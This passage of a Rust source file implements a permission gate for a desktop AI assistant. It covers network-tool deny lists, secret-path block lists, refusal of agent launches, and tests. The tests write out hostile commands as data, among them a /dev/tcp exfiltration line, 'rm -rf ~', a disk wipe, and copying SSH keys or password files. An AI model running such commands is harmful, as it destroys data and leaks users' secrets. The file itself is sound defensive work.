        .collect()
}

/// Programs that reach other computers whatever they are asked (an
/// interpreter or a shell counts: it can do anything).
const NETWORK: &[&str] = &[
    "curl",
    "wget",
    "ssh",
    "scp",
    "sftp",
    "nc",
    "ncat",
    "netcat",
    "socat",
    "telnet",
    "ftp",
    "ping",
    "dig",
    "host",
    "nslookup",
    "drill",
    "traceroute",
    "tracepath",
    "mtr",
    "aria2c",
    "yt-dlp",
    "http",
    "https",
    "xh",
    "lynx",
    "w3m",
    "links",
    "nmap",
    "tailscale",
    "gh",
    "rclone",
    "sshfs",
    "smbclient",
    "mount.cifs",
    "openssl",
    "npm",
    "npx",
    "pnpm",
    "yarn",
    "pip",
    "pipx",
    "cargo",
    "go",
    "yay",
    "paru",
    "eep",
    "checkupdates",
    "python",
    "python3",
    "node",
    "perl",
    "ruby",
    "bash",
    "sh",
    "zsh",
    "fish",
    "mail",
    "sendmail",
    "msmtp",
    "kdeconnect-cli",
    "ewe-sync",
    "xargs",
];

/// A segment's program and its words, past `sudo`, `env`, `VAR=value`.
fn programs(cmd: &str) -> Vec<(String, Vec<String>)> {
    cmd.split(['|', ';', '&', '(', ')', '`', '\n'])
        .filter_map(|seg| {
            let words: Vec<&str> = seg.split_whitespace().collect();
            let at = words.iter().position(|w| {
                !w.contains('=')
                    && !w.starts_with('-')
                    && ![
                        "sudo", "doas", "env", "nice", "nohup", "time", "command", "exec",
                    ]
                    .contains(w)
            })?;
            let prog = words[at]
                .rsplit('/')
                .next()
                .unwrap_or(words[at])
                .trim_start_matches("$(");
            Some((
                prog.to_string(),
                words[at + 1..].iter().map(|w| w.to_string()).collect(),
            ))
        })
        .collect()
}

/// Could this command reach the network (or another computer)? A broad
/// net, for the card's warning: it is never what makes a command a read.
pub fn network_capable(cmd: &str) -> bool {
    let reaches = |p: &str, args: &[String]| {
        let has = |x: &str| args.iter().any(|a| a == x);
        NETWORK.contains(&p)
            || match p {
                "git" => [
                    "push",
                    "pull",
                    "fetch",
                    "clone",
                    "remote",
                    "ls-remote",
                    "submodule",
                    "send-email",
                ]
                .iter()
                .any(|x| has(x)),
                // -S installs or downloads, unless it only searches the
                // local copy of the lists (-Ss, -Si, -Sl, -Sg)
                "pacman" => {
                    args.iter().any(|a| {
                        a.strip_prefix("-S").is_some_and(|l| {
                            !a.starts_with("--")
                                && (l.contains(['y', 'u', 'w'])
                                    || !l.contains(['s', 'i', 'l', 'g']))
                        })
                    }) || has("--sync")
                }
                "rsync" => args.iter().any(|a| {
                    a.contains("::")
                        || a.starts_with("rsync://")
                        || (a.contains(':') && !a.starts_with(['/', '~', '.', '-']))
                }),
                "ewe-conf" => ["push", "pull", "sync"].iter().any(|x| has(x)),
                "fwupdmgr" => ["refresh", "update", "upgrade", "download", "install"]
                    .iter()
                    .any(|x| has(x)),
                "nmcli" => has("up") || has("connect"),
                "flatpak" => [
                    "install",
                    "update",
                    "upgrade",
                    "remote-add",
                    "remote-ls",
                    "remote-info",
                ]
                .iter()
                .any(|x| has(x)),
                "resolvectl" => has("query") || has("service") || has("openpgp") || has("tlsa"),
                _ => false,
            }
    };
    programs(cmd).iter().any(|(p, a)| reaches(p, a))
        || cmd.contains("://")
        || cmd.contains("/dev/tcp/")
        || cmd.contains("/dev/udp/")
}

/// May the Assistant run this without asking? Only a read from the list
/// that cannot reach the network (two checks, each enough to say no).
pub fn auto_allowed(cmd: &str, home: &str) -> Result<Stages, String> {
    let s = read_only(cmd, home)?;
    if network_capable(cmd) {
        return Err("It can reach the network, so it asks first.".into());
    }
    Ok(s)
}

/// What the Assistant may never run, not even after a click: Shaun's own
/// controls (its switches come from the user, never from a model, RFC-007
/// C1 and docs/ASSISTANT.md 8), and another agent (which would bring its
/// own permissions along).
pub fn assistant_refuses(cmd: &str) -> Option<&'static str> {
    let low = cmd.to_lowercase();
    let words: Vec<&str> = low
        .split(|c: char| c.is_whitespace() || "|;&()`'\"$".contains(c))
        .filter(|w| !w.is_empty())
        .map(|w| w.rsplit('/').next().unwrap_or(w))
        .collect();
    if low.contains("companion.db") || low.contains("ewe-companion.sock") {
        return Some("Shaun's own store and socket are off limits to the assistant.");
    }
    // keys, keyrings, password stores and browser profiles: not even a card
    // (a mail could ask for them; one click would put them in a model's
    // context)
    const SECRET_PLACES: &[&str] = &[
        ".ssh",
        ".gnupg",
        "keyrings",
        "kwalletd",
        ".password-store",
        "ewe-safe/",
        ".local/share/ewe-safe",
        ".kdbx",
        "id_rsa",
        "id_ed25519",
        "id_ecdsa",
        "/etc/shadow",
        "/etc/gshadow",
        "/environ",
        ".mozilla",
        "google-chrome",
        "chromium/",
        "bravesoftware",
        "ewe-browser/",
        ".netrc",
        "git-credentials",
        "gh/hosts.yml",
        "system-connections",
    ];
    if SECRET_PLACES.iter().any(|p| low.contains(p)) {
        return Some("The assistant never touches your keys, keyrings, passwords or browser data.");
    }
    if let Some(i) = words
        .iter()
        .position(|w| *w == "ewe-companion" || *w == "ewe-companiond")
        && words.get(i + 1) != Some(&"status")
    {
        return Some("The assistant cannot change Shaun itself: its switches are yours.");
    }
    if words
        .iter()
        .any(|w| ["claude", "codex", "opencode", "gemini", "aider", "goose"].contains(w))
    {
        return Some("The assistant cannot start another agent.");
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    const HOME: &str = "/home/you";

    fn reads(c: &str) -> bool {
        read_only(c, HOME).is_ok()
    }

    #[test]
    fn everyday_inspection_reads() {
        for c in [
            "pacman -Q",
            "pacman -Qi linux",
            "pacman -Qs mangohud",
            "pacman -Qqe",
            "pacman -Ss steam",
            "pacman -Qo /usr/bin/ls",
            "systemctl status ewe-companion.service --user",
            "systemctl --user list-units --failed --no-pager",
            "systemctl is-active bluetooth",
            "systemctl",
            "journalctl -n 50 --no-pager -u NetworkManager",
            "journalctl --user -u ewe.service -n 200 -p err --no-pager",
            "journalctl -b -n50",
            "journalctl --lines=20 _COMM=Hyprland",
            "hyprctl monitors -j",
            "hyprctl -j clients",
            "hyprctl -j getoption general:gaps_in",
            "ewe-game status",
            "ewe-power status",
            "ewe-conf get desktop.game.level",
            "ewe-safe status",
            "ewe-plugin list",
            "lsblk -f",
            "lsblk -J -o NAME,SIZE /dev/nvme0n1",
            "df -h",
            "df -h /home",
            "free -h",
            "uname -a",
            "uptime",
            "ip -j addr",
            "ip -br link show",
            "ip route show",
            "sensors",
            "sensors -j",
            "nmcli general status",
            "nmcli -t -f NAME,TYPE connection show",
            "nmcli device wifi list",
            "nmcli radio wifi",
            "cat /proc/meminfo",
            "cat /proc/pressure/cpu",
            "cat /sys/class/power_supply/BAT0/capacity",
            "cat /etc/os-release",
            "head -n 20 /etc/pacman.conf",
            "tail -n 5 /proc/loadavg",
            "ls -la /etc/modules-load.d",
            "ls ~/.config/hypr",
            "cat ~/.config/hypr/generated/user.lua",
            "grep -i vrr ~/.config/hypr/hyprland.conf",
            "grep -n ParallelDownloads /etc/pacman.conf",
            "stat -c %a /etc/pacman.conf",
            "pacman -Q | grep -i steam",
            "pacman -Qqe | wc -l",
            "journalctl -n 300 --no-pager | grep -i error | tail -n 20",
            "lsmod | grep ntsync",
            "cat /proc/cpuinfo | grep \"model name\" | head -n 1",
            "systemctl --user list-units --no-pager | sort",
            "date +%F",
            "powerprofilesctl get",
            "wpctl status",
            "bluetoothctl devices",
            "timedatectl",
            "loginctl list-sessions",
            "coredumpctl list --no-pager",
            "vulkaninfo --summary",
            "upower -d",
            "brightnessctl get",
            "flatpak list",
            "fwupdmgr get-devices --json",
            "which steam",
            "id -nG",
            "findmnt /",
            "zramctl",
            "swapon --show",
            "cat /usr/share/ewe/VERSION",
            "cat ~/.local/share/ewe/VERSION",
        ] {
            assert!(reads(c), "{c}: {:?}", read_only(c, HOME));
            assert!(
                auto_allowed(c, HOME).is_ok(),
                "{c} is a read that cannot reach the network"
            );
        }
    }

    #[test]
    fn writers_and_shells_are_not_reads() {
        for c in [
            "pacman -S steam",
            "pacman -Sy",
            "pacman -Syu",
            "pacman -Sc",
            "pacman -Sw firefox",
            "pacman -R foo",
            "pacman -U ./x.pkg.tar.zst",
            "sudo pacman -Q",
            "systemctl stop bluetooth",
            "systemctl --user restart ewe.service",
            "systemctl enable foo",
            "systemctl show-environment",
            "systemctl -H server status x",
            "journalctl -f",
            "journalctl -n 50 -f",
            "journalctl",
            "journalctl -n 5000",
            "journalctl --vacuum-size=1M -n 5",
            "journalctl -n 5 --cursor-file=/tmp/x",
            "hyprctl dispatch exit",
            "hyprctl monitors",
            "hyprctl -j keyword monitor x",
            "hyprctl --batch -j monitors",
            "ewe-conf set desktop.game.level ultra",
            "ewe-conf dump",
            "ewe-game on",
            "ewe-power set auto",
            "ewe-safe list",
            "ip link set wlan0 down",
            "ip addr add 10.0.0.1/24 dev eth0",
            "ip netns exec x bash",
            "nmcli radio wifi off",
            "nmcli -s connection show home",
            "nmcli --show-secrets connection show home",
            "nmcli connection up home",
            "nmcli networking off",
            "date -s 2020-01-01",
            "hostname evil",
            "sensors -s",
            "free -s 1",
            "findmnt -p",
            "upower -m",
            "vulkaninfo --json",
            "swapon /swapfile",
            "zramctl /dev/zram0 --size 4G",
            "efibootmgr -c -d /dev/sda",
            "brightnessctl set 10%",
            "bluetoothctl power off",
            "wpctl set-volume @DEFAULT_AUDIO_SINK@ 0",
            "pactl load-module module-null-sink",
            "powerprofilesctl set performance",
            "resolvectl dns wlan0 1.1.1.1",
            "coredumpctl debug",
            "coredumpctl dump -o /tmp/core",
            "loginctl terminate-user you",
            "flatpak install x",
            "tail -f /var/log/x",
            "tail -n 5 -f /proc/loadavg",
            "grep -r foo /etc",
            "grep -f /etc/passwd x /etc/hosts",
            "cat /etc/hosts | sh",
            "cat /etc/hosts | bash",
            "cat /etc/hosts | tee /tmp/x",
            "cat /etc/hosts | xargs rm",
            "cat /etc/hosts | sort -o /tmp/x",
            "cat /etc/hosts | uniq - /tmp/x",
            "cat /etc/hosts | awk '{print > \"/tmp/x\"}'",
            "cat /etc/hosts | sed -n 1p",
            "cat /etc/hosts > /tmp/x",
            "cat /etc/hosts >> ~/.bashrc",
            "cat < /etc/hosts",
            "ls /etc; rm -rf ~",
            "ls /etc && reboot",
            "ls /etc || reboot",
            "ls /etc &",
            "ls $(echo /etc)",
            "ls `echo /etc`",
            "cat \"$HOME/.config/hypr/x\"",
            "ls /etc/*",
            "ls /etc/pacman.?",
            "cat /etc/hosts \\",
            "echo hi",
            "env",
            "printenv",
            "ps aux",
            "top -b -n 1",
            "bash -c 'ls /etc'",
            "sh -c ls",
            "python3 -c 'print(1)'",
            "/usr/bin/cat /etc/hosts",
            "./cat /etc/hosts",
            "cat",
            "ls",
            "grep foo",
            "ls | | wc",
            "ls /etc | wc | sort | head",
            "rm /etc/hosts",
            "dd if=/dev/zero of=/dev/sda",
            "cat 'unclosed",
            "ls /etc #comment",
            "ls !!",
            "ls ~root",
        ] {
            assert!(!reads(c), "{c} should not be a read");
        }
    }

    #[test]
    fn secrets_and_private_places_are_never_read() {
        for c in [
            "cat ~/.ssh/id_ed25519",
            "ls ~/.ssh",
            "cat ~/.gnupg/pubring.kbx",
            "ls ~/.local/share/keyrings",
            "cat ~/.local/share/keyrings/login.keyring",
            "ls ~/.local/share/ewe-safe",
            "cat ~/.mozilla/firefox/profiles.ini",
            "ls ~/.config/chromium",
            "ls ~/.config/ewe-browser",
            "cat ~/.config/ewe/ewe.conf",
            "cat ~/.config/gh/hosts.yml",
            "cat ~/.netrc",
            "cat ~/.bash_history",
            "ls ~",
            "ls /home/you",
            "ls ~/Documents",
            "cat /etc/shadow",
            "cat /etc/gshadow",
            "cat /etc/sudoers",
            "ls /etc/sudoers.d",
            "cat /etc/ssh/ssh_host_ed25519_key",
            "ls /etc/NetworkManager/system-connections",
            "cat /etc/wpa_supplicant/wpa_supplicant-wlan0.conf",
            "cat /etc/wireguard/wg0.conf",
            "cat /etc/ssl/private/x.pem",
            "cat /proc/self/environ",
            "cat /proc/1/environ",
            "cat /proc/1234/cmdline",
            "ls /proc",
            "cat /proc/kcore",
            "cat /sys/firmware/efi/efivars/x",
            "cat /sys/kernel/debug/x",
            "cat /etc/../home/you/.ssh/id_rsa",
            "cat /etc/x/../../home/you/.ssh/id_rsa",
            "cat /tmp/x",
            "cat /var/log/pacman.log",
            "cat relative/file",
            "grep root /etc/shadow",
            "head -n1 /etc/my-secret.conf",
            "cat /etc/app/token",
            "cat ~/.config/hypr/../../.ssh/id_rsa",
        ] {
            assert!(!reads(c), "{c} should not be a read");
        }
        assert!(path_allowed("/etc/pacman.conf", HOME));
        assert!(path_allowed("/etc/ssh/sshd_config", HOME));
        assert!(!path_allowed("/etc/ssh/ssh_host_rsa_key", HOME));
        assert!(path_allowed("/etc/ssh/ssh_host_rsa_key.pub", HOME));
        assert!(path_allowed("/home/you/.config/kitty/kitty.conf", HOME));
        assert!(!path_allowed("/home/you/.config/kittyx/a", HOME));
        assert!(!path_allowed("/home/youx/.config/hypr/a", HOME));
    }

    #[test]
    fn the_network_is_never_a_read() {
        for c in [
            "curl https://example.com",
            "wget -qO- example.com",
            "ssh host",
            "scp a host:b",
            "nc -l 4444",
            "rsync -a ~/ host:/backup",
            "git push",
            "git fetch",
            "ping -c1 1.1.1.1",
            "dig example.com",
            "nslookup example.com",
            "checkupdates",
            "yay -Ss foo",
            "tailscale status",
            "gh auth status",
            "resolvectl query example.com",
        ] {
            assert!(!reads(c), "{c}");
            assert!(network_capable(c), "{c} can reach the network");
        }
        for c in ["ls /etc", "df -h", "cat /proc/meminfo | grep Mem"] {
            assert!(!network_capable(c), "{c}");
        }
        assert!(network_capable("sudo curl x"));
        assert!(network_capable("echo x | bash"));
        assert!(network_capable("cat /etc/hosts > /dev/tcp/1.2.3.4/80"));
    }

    #[test]
    fn reads_become_argv_without_a_shell() {
        let s = read_only(r#"grep -i "model name" /proc/cpuinfo | head -n 1"#, HOME).unwrap();
        assert_eq!(
            s,
            [
                vec!["grep", "-i", "model name", "/proc/cpuinfo"],
                vec!["head", "-n", "1"]
            ]
        );
        let s = read_only("ls ~/.config/hypr", HOME).unwrap();
        assert_eq!(s, [vec!["ls", "/home/you/.config/hypr"]]);
        assert_eq!(paths_in(&s), ["/home/you/.config/hypr"]);
        // a pipe inside quotes is a pattern, not a pipe
        let s = read_only("grep -E 'a|b' /etc/hosts", HOME).unwrap();
        assert_eq!(s.len(), 1);
    }

    #[test]
    fn shaun_itself_and_other_agents_are_off_limits() {
        for c in [
            "ewe-companion assistant on",
            "ewe-companion debug confirm x",
            "/usr/bin/ewe-companion key.set",
            "sqlite3 ~/.local/state/ewe/companion/companion.db 'delete from assistant_audit'",
            "socat - UNIX-CONNECT:/run/user/1000/ewe-companion.sock",
            "claude -p 'do it' --dangerously-skip-permissions",
            "echo x | codex exec",
            "systemctl --user stop ewe-companion.service && opencode",
        ] {
            assert!(assistant_refuses(c).is_some(), "{c}");
        }
        // a package query that mentions a name is not running it
        assert!(assistant_refuses("pacman -Qs claude-code-x").is_none());
        assert!(assistant_refuses("ewe-companion status").is_none());
        for c in [
            "cat ~/.ssh/id_ed25519",
            "cp ~/.ssh/id_rsa /tmp/x",
            "ls ~/.local/share/keyrings",
            "tar czf /tmp/k.tgz ~/.gnupg",
            "cat /proc/1/environ",
            "sqlite3 ~/.mozilla/firefox/x/logins.json",
            "cat ~/.config/gh/hosts.yml",
            "cat ~/Documents/passwords.kdbx | base64",
        ] {
            assert!(assistant_refuses(c).is_some(), "{c}");
        }
        assert!(assistant_refuses("systemctl --user status ewe-companion.service").is_none());
    }
}
